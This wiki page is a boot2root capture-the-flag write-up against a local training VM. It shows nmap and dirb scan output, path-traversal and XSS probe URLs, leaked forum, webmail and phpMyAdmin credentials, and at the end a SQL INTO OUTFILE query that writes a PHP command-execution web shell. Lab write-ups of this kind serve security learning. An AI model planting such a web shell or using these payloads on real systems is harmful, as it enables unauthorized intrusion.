Welcome to the boot2root wiki!

**vulnerability walkthrough**

https://www.infosecarticles.com/sumo-1-vulnhub-walkthrough/

writeup:

The VM doesn't display its IP, but since my VM runs with the bridged adapter for the network, I can check from the admin page of my router.

Now checking the ports on the VM.

```console
henne@DESKTOP-41RB20U:~$ sudo nmap -p- -sV -O 192.168.178.62
Password:
Starting Nmap 7.93 ( https://nmap.org ) at 2023-01-03 19:11 CET
Nmap scan report for BornToSecHackMe.fritz.box (192.168.178.62)
Host is up (0.0044s latency).
Not shown: 65529 closed tcp ports (reset)
PORT    STATE SERVICE  VERSION
21/tcp  open  ftp      vsftpd 2.0.8 or later
22/tcp  open  ssh      OpenSSH 5.9p1 Debian 5ubuntu1.7 (Ubuntu Linux; protocol 2.0)
80/tcp  open  http     Apache httpd 2.2.22 ((Ubuntu))
143/tcp open  imap     Dovecot imapd
443/tcp open  ssl/http Apache httpd 2.2.22
993/tcp open  ssl/imap Dovecot imapd
MAC Address: 08:00:27:DE:E1:7A (Oracle VirtualBox virtual NIC)
Device type: general purpose
Running: Linux 3.X
OS CPE: cpe:/o:linux:linux_kernel:3
OS details: Linux 3.2 - 3.16
Network Distance: 1 hop
Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.68 seconds
```

As port 80 is open, we can check what's on there from the browser.

![hackme](https://user-images.githubusercontent.com/70098821/210267928-67787d32-6dfa-48d1-b30a-306c96909146.JPG)

trying to run a gobuster scan on the website at 80: https://www.kali.org/tools/gobuster/

guide for gobuster: https://null-byte.wonderhowto.com/how-to/scan-websites-for-interesting-directories-files-with-gobuster-0197226/

using this wordlist: https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/common.txt

responsecodes from http: https://null-byte.wonderhowto.com/forum/http-request-request-methods-and-http-response-codes-0179947/


***
# Dirb

## http

```console
madasanya:vulns>> dirb http://192.168.56.101/

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Jan  3 18:30:47 2023
URL_BASE: http://192.168.56.101/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612

---- Scanning URL: http://192.168.56.101/ ----
+ http://192.168.56.101/cgi-bin/ (CODE:403|SIZE:290)
==> DIRECTORY: http://192.168.56.101/fonts/
+ http://192.168.56.101/forum (CODE:403|SIZE:287)
+ http://192.168.56.101/index.html (CODE:200|SIZE:1025)
+ http://192.168.56.101/server-status (CODE:403|SIZE:295)

---- Entering directory: http://192.168.56.101/fonts/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

-----------------
END_TIME: Tue Jan  3 18:31:06 2023
DOWNLOADED: 4612 - FOUND: 4
```

## https

```console
madasanya:vulns>>dirb https://192.168.56.101/

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Jan  3 18:33:24 2023
URL_BASE: https://192.168.56.101/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612

---- Scanning URL: https://192.168.56.101/ ----
+ https://192.168.56.101/cgi-bin/ (CODE:403|SIZE:291)
==> DIRECTORY: https://192.168.56.101/forum/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/
+ https://192.168.56.101/server-status (CODE:403|SIZE:296)
==> DIRECTORY: https://192.168.56.101/webmail/

---- Entering directory: https://192.168.56.101/forum/ ----
+ https://192.168.56.101/forum/backup (CODE:403|SIZE:295)
+ https://192.168.56.101/forum/config (CODE:403|SIZE:295)
==> DIRECTORY: https://192.168.56.101/forum/images/
==> DIRECTORY: https://192.168.56.101/forum/includes/
+ https://192.168.56.101/forum/index (CODE:200|SIZE:4935)
+ https://192.168.56.101/forum/index.php (CODE:200|SIZE:4935)
==> DIRECTORY: https://192.168.56.101/forum/js/
==> DIRECTORY: https://192.168.56.101/forum/lang/
==> DIRECTORY: https://192.168.56.101/forum/modules/
==> DIRECTORY: https://192.168.56.101/forum/templates_c/
==> DIRECTORY: https://192.168.56.101/forum/themes/
==> DIRECTORY: https://192.168.56.101/forum/update/

---- Entering directory: https://192.168.56.101/phpmyadmin/ ----
+ https://192.168.56.101/phpmyadmin/favicon.ico (CODE:200|SIZE:18902)
+ https://192.168.56.101/phpmyadmin/index.php (CODE:200|SIZE:7540)
==> DIRECTORY: https://192.168.56.101/phpmyadmin/js/
+ https://192.168.56.101/phpmyadmin/libraries (CODE:403|SIZE:303)
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/
+ https://192.168.56.101/phpmyadmin/phpinfo.php (CODE:200|SIZE:7540)
+ https://192.168.56.101/phpmyadmin/setup (CODE:401|SIZE:482)
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/

---- Entering directory: https://192.168.56.101/webmail/ ----
+ https://192.168.56.101/webmail/class (CODE:403|SIZE:296)
==> DIRECTORY: https://192.168.56.101/webmail/config/
+ https://192.168.56.101/webmail/functions (CODE:403|SIZE:300)
+ https://192.168.56.101/webmail/help (CODE:403|SIZE:295)
==> DIRECTORY: https://192.168.56.101/webmail/images/
+ https://192.168.56.101/webmail/include (CODE:403|SIZE:298)
+ https://192.168.56.101/webmail/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/locale (CODE:403|SIZE:297)
==> DIRECTORY: https://192.168.56.101/webmail/plugins/
==> DIRECTORY: https://192.168.56.101/webmail/src/
==> DIRECTORY: https://192.168.56.101/webmail/themes/

---- Entering directory: https://192.168.56.101/forum/images/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/includes/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/js/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/lang/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/modules/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/templates_c/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/themes/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/forum/update/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.
    (Use mode '-w' if you want to scan it anyway)

---- Entering directory: https://192.168.56.101/phpmyadmin/js/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/js/jquery/

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ar/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/be/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/bg/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ca/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/cs/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/da/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/de/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/el/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/es/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/et/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/fi/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/fr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/gl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/hi/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/hr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/hu/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/id/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/it/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ja/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/lt/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/nl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/pl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/pt_BR/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ro/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/ru/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/si/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sk/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sl/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/sv/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/tr/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/uk/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/zh_CN/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/locale/zh_TW/

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/

---- Entering directory: https://192.168.56.101/webmail/config/ ----
+ https://192.168.56.101/webmail/config/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/images/ ----
+ https://192.168.56.101/webmail/images/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/plugins/ ----
==> DIRECTORY: https://192.168.56.101/webmail/plugins/administrator/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/calendar/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/demo/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/fortune/
+ https://192.168.56.101/webmail/plugins/index.php (CODE:302|SIZE:0)
==> DIRECTORY: https://192.168.56.101/webmail/plugins/info/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/test/
==> DIRECTORY: https://192.168.56.101/webmail/plugins/translate/

---- Entering directory: https://192.168.56.101/webmail/src/ ----
+ https://192.168.56.101/webmail/src/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/themes/ ----
==> DIRECTORY: https://192.168.56.101/webmail/themes/css/
+ https://192.168.56.101/webmail/themes/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/phpmyadmin/js/jquery/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ar/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/be/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/bg/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ca/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/cs/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/da/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/de/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/el/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/es/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/et/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/fi/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/fr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/gl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/hi/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/hr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/hu/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/id/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/it/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ja/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/lt/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/nl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/pl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/pt_BR/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ro/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/ru/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/si/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sk/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sl/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/sv/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/tr/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/uk/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/zh_CN/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/locale/zh_TW/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/css/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/img/
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/jquery/

---- Entering directory: https://192.168.56.101/webmail/plugins/administrator/ ----
+ https://192.168.56.101/webmail/plugins/administrator/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/webmail/plugins/calendar/ ----
+ https://192.168.56.101/webmail/plugins/calendar/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/calendar/README (CODE:200|SIZE:887)

---- Entering directory: https://192.168.56.101/webmail/plugins/demo/ ----
+ https://192.168.56.101/webmail/plugins/demo/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/demo/README (CODE:200|SIZE:837)

---- Entering directory: https://192.168.56.101/webmail/plugins/fortune/ ----
+ https://192.168.56.101/webmail/plugins/fortune/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/fortune/README (CODE:200|SIZE:485)

---- Entering directory: https://192.168.56.101/webmail/plugins/info/ ----
+ https://192.168.56.101/webmail/plugins/info/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/info/README (CODE:200|SIZE:1632)

---- Entering directory: https://192.168.56.101/webmail/plugins/test/ ----
+ https://192.168.56.101/webmail/plugins/test/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/test/README (CODE:200|SIZE:505)

---- Entering directory: https://192.168.56.101/webmail/plugins/translate/ ----
+ https://192.168.56.101/webmail/plugins/translate/index.php (CODE:302|SIZE:0)
+ https://192.168.56.101/webmail/plugins/translate/README (CODE:200|SIZE:1730)

---- Entering directory: https://192.168.56.101/webmail/themes/css/ ----
+ https://192.168.56.101/webmail/themes/css/index.php (CODE:302|SIZE:0)

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/css/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/img/ ----

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/jquery/ ----
==> DIRECTORY: https://192.168.56.101/phpmyadmin/themes/original/jquery/images/

---- Entering directory: https://192.168.56.101/phpmyadmin/themes/original/jquery/images/ ----

-----------------
END_TIME: Tue Jan  3 18:48:37 2023
DOWNLOADED: 276720 - FOUND: 36
```

## dirb cgi vulns

https://www.hackers-arise.com/post/2016/12/13/web-app-hacling-part-4-using-dirb-to-find-hidden-directories

<details>
<summary>click me</summary>

```console
madasanya:vulns>>dirb http://192.168.56.101 /usr/share/dirb/wordlists/vulns/cgis.txt 

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Tue Jan  3 14:44:39 2023
URL_BASE: http://192.168.56.101/
WORDLIST_FILES: /usr/share/dirb/wordlists/vulns/cgis.txt

-----------------

GENERATED WORDS: 3388

---- Scanning URL: http://192.168.56.101/ ----
+ http://192.168.56.101/./ (CODE:200|SIZE:1025)
+ http://192.168.56.101/%NETHOOD%/ (CODE:400|SIZE:306)
+ http://192.168.56.101/?mod=node&nid=some_thing&op=view (CODE:200|SIZE:1025)
+ http://192.168.56.101/?mod=some_thing&op=browse (CODE:200|SIZE:1025)
+ http://192.168.56.101// (CODE:200|SIZE:1025)
+ http://192.168.56.101/?Open (CODE:200|SIZE:1025)
+ http://192.168.56.101/?OpenServer (CODE:200|SIZE:1025)
+ http://192.168.56.101/%2e/ (CODE:200|SIZE:1025)
+ http://192.168.56.101/%a%s%p%d (CODE:400|SIZE:306)
+ http://192.168.56.101/default.htm%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20% (CODE:400|SIZE:306)
+ http://192.168.56.101/cgi-bin/ssi//%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd (CODE:400|SIZE:306)
+ http://192.168.56.101/%2E%2E/%2E%2E/%2E%2E/%2E%2E/%2E%2E/windows/win.ini (CODE:400|SIZE:306)
+ http://192.168.56.101/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd (CODE:400|SIZE:306)
+ http://192.168.56.101/?mod=<script>alert(document.cookie)</script>&op=browse (CODE:200|SIZE:1025)
+ http://192.168.56.101/?sql_debug=1 (CODE:200|SIZE:1025)
+ http://192.168.56.101/// (CODE:200|SIZE:1025)
+ http://192.168.56.101/doc/ (CODE:403|SIZE:286)
+ http://192.168.56.101/cgi-bin/ (CODE:403|SIZE:290)
+ http://192.168.56.101/server-status (CODE:403|SIZE:295)
+ http://192.168.56.101/?PageServices (CODE:200|SIZE:1025)
+ http://192.168.56.101/?wp-cs-dump (CODE:200|SIZE:1025)
+ http://192.168.56.101/forum/ (CODE:403|SIZE:288)
+ http://192.168.56.101/icons/ (CODE:403|SIZE:288)
+ http://192.168.56.101//////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////// (CODE:200|SIZE:1025)
+ http://192.168.56.101/?pattern=/etc/*&sort=name (CODE:200|SIZE:1025)
+ http://192.168.56.101/?D=A (CODE:200|SIZE:1025)
+ http://192.168.56.101/?N=D (CODE:200|SIZE:1025)
+ http://192.168.56.101/?S=A (CODE:200|SIZE:1025)
+ http://192.168.56.101/?M=A (CODE:200|SIZE:1025)
+ http://192.168.56.101/?\"><script>alert('Vulnerable');</script> (CODE:200|SIZE:1025)

-----------------
END_TIME: Tue Jan  3 14:44:48 2023
DOWNLOADED: 3388 - FOUND: 30
```
</details>

***

# Forum

![image](https://user-images.githubusercontent.com/64751701/210416615-d139cede-5275-486a-a0f0-1681bd87b053.png)

```!q\]Ej?*5K5cy*AJ```

-> Possible to log in with that user and post on the forum 

![image](https://user-images.githubusercontent.com/64751701/210415424-e5008133-a2af-45ce-a958-51218c2eccb7.png)

from here go to user details and get the user email.
then from the found dirb https output check **https://192.168.56.101/webmail** and enter the email _laurie@borntosec.net_ and the password of user lmezard.

email contents: 

```
Hey Laurie,

You cant connect to the databases now. Use root/Fg-'kKXBj87E:aJ$

Best regards.
```

-> use to login to `192.168.56.101/phpmyadmin` with _root_ and pw `Fg-'kKXBj87E:aJ$`

***

SQL injection

https://www.securitynewspaper.com/2020/11/30/how-to-hack-mysql-databases-pentesting-phpmyadmin/

![image](https://user-images.githubusercontent.com/64751701/210547452-a8070639-d91c-4615-ba26-faccffdbd078.png)
```console
SELECT "<HTML><BODY><FORM METHOD=\"GET\" NAME=\"myform\" ACTION=\"\"><INPUT TYPE=\"text\" NAME=\"cmd\"><INPUT TYPE=\"submit\" VALUE=\"Send\"><\FORM><pre><?php if($GET['cmd']){system($_GET[\'cmd\']);} ?> <\pre><\BODY><\HTML>" INTO OUTFILE 'wshell.php'
```

The file is saved in /var/lib/mysql/
